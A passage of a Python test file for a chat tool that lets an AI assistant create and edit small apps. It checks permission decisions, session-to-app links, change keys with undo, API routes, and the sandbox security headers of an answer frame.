    assert chattools.decide("app_page_edit", {"app": "Team tasks", "edits": [{}, {}]}, ask).title == "Change the page of Team tasks?"
    assert chattools.decide("app_page_write", {"app": "Team tasks", "page": "x"}, ask).title == "Write the page of Team tasks?"
    assert chattools.decide("app_data_write", {"app": "Team tasks", "name": "rows"}, ask).title == "Save the data file rows in Team tasks?"
    for name in ("app_create", "app_page_write", "app_page_edit", "app_data_write"):
        assert chattools.decide(name, {"app": "Team tasks", "name": "x"}, tool_ctx(vault, "auto")).action == "allow"
        assert chattools.decide(name, {"app": "Team tasks", "name": "x"}, tool_ctx(vault, "auto", read_only=[vault])).action == "deny"


def test_a_chat_belongs_to_the_first_app_it_makes(db, vault) -> None:
    from core.database import ChatSession

    session = chat.create_session(db)
    ctx = tool_ctx(vault, session_id=session.id, turn="t3")
    asyncio.run(chattools.run("app_create", {"name": "Books"}, ctx))
    asyncio.run(chattools.run("app_create", {"name": "Films"}, ctx))
    db.expire_all()
    assert db.get(ChatSession, session.id).app_id == "Books"
    assert [s["id"] for s in chat.list_sessions(db, app_id="books")] == [session.id]
    assert chat.session_summary(db.get(ChatSession, session.id))["app"] == "Books"


def test_a_chat_about_an_app_is_told_the_app_and_how_to_change_it(db, vault) -> None:
    make(vault, "Sales", "dashboard")
    apps.write_data(vault, "Sales", "monthly", rows=[{"month": "2010-11", "revenue": 1}])
    appchat.set_errors("Sales", [{"message": "TypeError: rows is undefined", "at": 1}])
    session = chat.create_session(db, app_id="Sales")
    fake = FakeModel([[("text", "It shows monthly revenue.")]])

    async def go():
        return [e async for e in chat.run_turn(session.id, "What does this show?", web=False, transport=fake.transport)]

    asyncio.run(go())
    system = fake.requests[0]["body"]["messages"][0]["content"]
    assert 'This chat is about the app "Sales"' in system and "monthly (1 rows: month, revenue)" in system
    assert "TypeError: rows is undefined" in system and "app_page_edit" in system and "athena.data" in system
    appchat.set_errors("Sales", [])


def test_an_answer_that_changes_an_app_says_so_with_its_key(db, vault) -> None:
    make(vault)
    session = chat.create_session(db)
    anchor = next(line for line in apps.get_app(vault, "Team tasks")["html"].splitlines() if "athena.onData" in line)
    fake = FakeModel([[("call", "app_page_edit", {"app": "Team tasks", "edits": [{"find": anchor, "replace": anchor + " // x"}]})],
                      [("text", "Done.")]])

    async def go():
        return [e async for e in chat.run_turn(session.id, "Tweak it", web=False, transport=fake.transport)]

    events = asyncio.run(go())
    changed = [e for e in events if e["type"] == "app"]
    assert changed and changed[0]["app"]["app"] == "Team tasks" and changed[0]["app"]["changes"] == ["page"]
    key = changed[0]["app"]["key"]
    assert apps.versions(vault, "Team tasks")[0]["key"] == key
    messages = chat.transcript(db, session.id)
    answer = [m for m in messages if m["role"] == "assistant"][-1]
    assert answer["apps"] == [{"app": "Team tasks", "name": "Team tasks", "change": "page", "key": key, "changes": ["page"]}], \
        "the line under the answer is kept"


def test_app_routes_for_chat_errors_undo_and_rename(client, vault, db) -> None:
    from core.database import ChatSession

    make(vault, "Sales", "dashboard")
    session = client.post("/api/chat/sessions", json={"app": "sales"}).json()["session"]
    assert session["app"] == "Sales"
    assert client.post("/api/chat/sessions", json={"app": "Nope"}).status_code == 404
    assert [s["id"] for s in client.get("/api/chat/sessions", params={"app": "Sales"}).json()["sessions"]] == [session["id"]]
    assert client.post("/api/apps/Sales/errors", json={"errors": [{"message": "boom", "at": 5}]}).json()["errors"][0]["message"] == "boom"
    assert client.get("/api/apps/Sales").json()["app"]["errors"][0]["message"] == "boom"
    html = apps.get_app(vault, "Sales")["html"]
    apps.set_page(vault, "Sales", html + "<!-- x -->", key="k1")
    assert client.post("/api/apps/Sales/undo-change", json={"key": "k1"}).json()["app"]["html"] == html
    assert client.post("/api/apps/Sales/undo-change", json={"key": "k1"}).status_code == 400
    client.patch("/api/apps/Sales", json={"name": "Revenue"})
    db.expire_all()
    assert db.get(ChatSession, session["id"]).app_id == "Revenue", "a renamed app keeps its chats"
    assert appchat.errors("Revenue")[0]["message"] == "boom"
    appchat.set_errors("Revenue", [])


def test_describe_your_own_makes_an_empty_app_for_its_chat(client, vault) -> None:
    app = client.post("/api/apps", json={"kind": "custom", "name": "Books", "describe": "A reading list"}).json()["app"]
    assert app["id"] == "Books" and app["description"] == "A reading list"
    assert apppage.EMPTY_MARK in apps.get_app(vault, "Books")["html"]
    assert client.post("/api/apps", json={"kind": "custom", "describe": "  "}).status_code == 400


def test_a_page_cut_off_in_the_tool_call_says_the_answer_ran_out_of_room(vault) -> None:
    make(vault)
    result = asyncio.run(chattools.run("app_page_write", {"_raw": '{"app": "Team tasks", "page": "<main class=\\"app\\"><script>var rows = ['}, tool_ctx(vault)))
    assert not result.ok and "ran out of room" in result.content and "Nothing was changed" in result.content
    assert result.step == "Could not use app_page_write: it was cut off"


def test_an_app_is_found_whatever_the_case_of_its_name(vault) -> None:
    make(vault, "Sales", "dashboard")
    assert apps.get_app(vault, "sales")["id"] == "Sales"
    assert apps.get_app(vault, "SALES")["id"] == "Sales"
    with pytest.raises(NotFound):
        apps.get_app(vault, "Sale")


def test_the_answer_frame_is_the_app_sandbox_and_holds_no_answer(client) -> None:
    """Diagrams and small apps in an answer (```widget, static/js/chatui/answerframe.js) run in
    the app kit's sandbox; the block's HTML arrives by message, never in this page."""
    page = client.get("/api/chat/answer-frame", params={"theme": "dark"})
    assert page.status_code == 200 and page.headers["content-type"].startswith("text/html")
    policy = page.headers["content-security-policy"]
    for part in ("default-src 'none'", "connect-src 'none'", "form-action 'none'", "frame-ancestors 'self'", "sandbox allow-scripts"):
        assert part in policy
    assert page.headers["x-frame-options"] == "SAMEORIGIN"
    body = page.text
    assert "svg.style.aspectRatio" in body
    assert 'data-theme="dark"' in body and 'id="widget"' in body and "athena:widget" in body and "athena.start()" in body
    assert "http://" not in body.replace("http://www.w3.org/2000/svg", "") and "https://" not in body
    assert '<html lang="en" data-theme="light">' in client.get("/api/chat/answer-frame", params={"theme": "x"}).text
    # Only a GET of that exact path gets the frame policy.
    assert client.get("/api/chat/answer-frame/x").headers.get("x-frame-options") in ("DENY", None)
